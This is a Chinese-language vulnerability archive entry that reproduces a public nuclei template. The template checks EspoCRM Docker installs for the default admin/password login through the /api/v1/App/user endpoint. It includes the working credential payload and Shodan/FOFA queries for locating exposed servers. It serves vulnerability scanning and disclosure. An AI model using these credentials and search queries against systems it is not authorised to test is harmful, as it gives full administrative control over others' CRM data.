---
title: 'espocrm-default-login: EspoCRM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: espocrm
product: espocrm
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/espocrm/espocrm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BFxpSPwpW3RGYYVVdN4bGHuG6Ra0uAvHwOm050J56015UEHUR7puEmXYndo0vDVNBoyBsizI3TXaVPRV6Yw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/espocrm/espocrm-default-login.yaml
---

# espocrm-default-login: EspoCRM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BFxpSPwpW3RGYYVVdN4bGHuG6Ra0uAvHwOm050J56015UEHUR7puEmXYndo0vDVNBoyBsizI3TXaVPRV6Yw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：espocrm
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

The official EspoCRM Docker image creates the administrator account admin with the password password on first start when ESPOCRM_ADMIN_USERNAME and ESPOCRM_ADMIN_PASSWORD are not set. An attacker who logs in with these credentials gains full administrative control over the CRM, including all accounts, contacts, leads, opportunities, emails, users, roles, API users and system settings.

## PoC

```yaml
id: espocrm-default-login

info:
  name: EspoCRM - Default Login
  author: s4e-io
  severity: high
  description: |
    The official EspoCRM Docker image creates the administrator account admin with the password password on first start when ESPOCRM_ADMIN_USERNAME and ESPOCRM_ADMIN_PASSWORD are not set. An attacker who logs in with these credentials gains full administrative control over the CRM, including all accounts, contacts, leads, opportunities, emails, users, roles, API users and system settings.
  reference:
    - https://docs.espocrm.com/administration/docker/installation/
    - https://github.com/espocrm/espocrm-docker/blob/10.1.4/docker-entrypoint.sh
    - https://github.com/espocrm/espocrm-docker/blob/10.1.4/README.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:espocrm:espocrm:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: espocrm
    product: espocrm
    shodan-query: html:"Powered by EspoCRM"
    fofa-query: body="Powered by EspoCRM"
  tags: espocrm,default-login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/App/user"

    headers:
      Espo-Authorization: "{{base64(username + ':' + password)}}"

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - password

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"userName\":\"admin\"", "\"type\":\"admin\"", "\"acl\":{\"table\":", "\"appParams\":")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4b0a00483046022100ee5d259c7e1ea7782db65fb14657377bc97d56bcb75495a6dbccb0e6f8c3f16c022100b873c4a07a92e317007c630fca813e202c523ea5d615bc16a2efacf1a4c645ec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_espocrm-default-login-espocrm-default-login.yaml`](../../pocs/2026/2026_espocrm-default-login-espocrm-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/espocrm/espocrm-default-login.yaml
